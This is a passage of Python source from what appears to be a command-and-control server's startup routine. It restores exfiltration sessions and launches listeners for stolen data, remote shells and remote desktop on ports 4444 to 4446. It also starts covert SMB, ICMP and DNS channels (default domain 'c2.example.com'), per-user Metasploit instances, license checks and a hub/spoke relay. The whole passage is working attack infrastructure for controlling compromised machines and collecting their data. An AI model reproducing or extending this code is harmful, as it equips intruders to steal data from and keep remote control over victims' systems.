            esess = ExfilSession(folder, addr, None, user_id=user_id, os_type=os_type)
            # Keep the real transport (icmp, ws, dns, smb, deaddrop) across restarts.
            esess.via = row.get("transport_via") or "https"
            esess.last_seen = updated_at  # use DB value so stale-reaper fires correctly
            shell_sessions[folder] = esess
        if seal_hex:
            seal_session_keys[sid] = bytes.fromhex(seal_hex)
        # Clear disconnected_at so the session shows as active after restore
        try:
            await _db.upsert_session(folder, user_id, addr=addr,
                                     transport_via=row.get("transport_via") or "https",
                                     os_type=os_type)
        except Exception:
            pass
        restored += 1
    if restored:
        print(f"[+] Restored {restored} HTTP session(s) from database")
    if stale_dropped:
        print(f"[+] Dropped {stale_dropped} stale HTTP session(s) that went offline before restart")

    from .relay import init_relays, stop_relays
    await init_relays()

    from .state import register_listener

    def _report_listener_death(task: asyncio.Task, name: str):
        """A listener that cannot bind used to die without a word (DNS on a taken
        port was invisible). Print why it stopped instead."""
        try:
            task.result()
        except asyncio.CancelledError:
            pass
        except Exception as e:
            print(f"[!] {name} listener stopped: {e}")

    t1 = asyncio.create_task(start_receiver(4445))
    t1.add_done_callback(lambda t: _report_listener_death(t, "Exfil"))
    register_listener("exfil", "tcp", 4445, t1)

    t2 = asyncio.create_task(start_shell_listener(4444))
    t2.add_done_callback(lambda t: _report_listener_death(t, "Shell"))
    register_listener("shell", "tcp", 4444, t2)

    t3 = asyncio.create_task(_periodic_cleanup())
    t3b = asyncio.create_task(_periodic_license_expiry_check())

    from .db_backup import periodic_auto_backup
    from .backup_scheduler import run_scheduler as _run_backup_scheduler
    t3c = asyncio.create_task(periodic_auto_backup())
    t3d = asyncio.create_task(_run_backup_scheduler())

    t4 = asyncio.create_task(start_desktop_listener(4446))
    t4.add_done_callback(lambda t: _report_listener_death(t, "Desktop"))
    register_listener("desktop", "tcp", 4446, t4)

    from .listeners_smb import start_smb_listener
    from .listeners_icmp import start_icmp_listener
    from .listeners_dns import start_dns_listener

    t5 = asyncio.create_task(start_smb_listener(port=4455, http_port=8443))
    t5.add_done_callback(lambda t: _report_listener_death(t, "SMB"))
    register_listener("smb", "smb", 4455, t5)

    t6 = asyncio.create_task(start_icmp_listener(http_port=8443))
    t6.add_done_callback(lambda t: _report_listener_death(t, "ICMP"))
    register_listener("icmp", "icmp", 0, t6)

    dns_cfg = await _sc.get_config()
    dns_port = int(dns_cfg.get("dns_listen_port") or 5353)
    dns_domain = str(dns_cfg.get("dns_domain") or "c2.example.com")
    t7 = asyncio.create_task(start_dns_listener(port=dns_port, domain=dns_domain, http_port=8443))
    t7.add_done_callback(lambda t: _report_listener_death(t, "DNS"))
    register_listener("dns", "dns", dns_port, t7)

    register_listener("http", "http", 8000, None)

    from .metrics_collector import run_collector
    t_metrics = asyncio.create_task(run_collector(0.5))

    from .msf_manager import _periodic_update_check, _user_instance_reaper, ensure_user_instance
    t_msf_check = asyncio.create_task(_periodic_update_check())
    t_msf_reaper = asyncio.create_task(_user_instance_reaper())

    # Warm-start MSF for users with msf_enabled=True
    try:
        msf_users = await _db.get_db()
        rows = await msf_users.execute_fetchall(
            "SELECT id FROM users WHERE permissions IS NOT NULL")
        for row in rows:
            uid = row["id"]
            try:
                perms = await _db.get_user_permissions(uid)
                if perms.get("msf_enabled"):
                    asyncio.ensure_future(ensure_user_instance(uid))
            except Exception:
                pass
    except Exception:
        pass

    # Spoke mode: connect to hub
    from .state import IS_SPOKE, SPOKE_HUB_URL, SPOKE_ID, SPOKE_SECRET
    if IS_SPOKE:
        if SPOKE_HUB_URL and SPOKE_SECRET:
            from .spoke_client import start as _spoke_start
            asyncio.ensure_future(_spoke_start(SPOKE_HUB_URL, SPOKE_ID, SPOKE_SECRET))
            print(f"[+] Spoke mode: connecting to hub at {SPOKE_HUB_URL} as '{SPOKE_ID}'")
        else:
            print("[!] Spoke mode enabled but SPOKE_HUB_URL or SPOKE_SECRET not set — spoke client not started")

    yield

    for t in [t1, t2, t3, t3b, t3c, t4, t5, t6, t7, t_metrics, t_msf_check, t_msf_reaper]:
        t.cancel()
        try:
            await t
        except (asyncio.CancelledError, Exception):
            pass

    from .msf_manager import stop_msf as _msf_stop, kill_all_user_instances as _msf_kill_all
    await _msf_stop()
    await _msf_kill_all()

    await stop_relays()
    await _db.close_db()
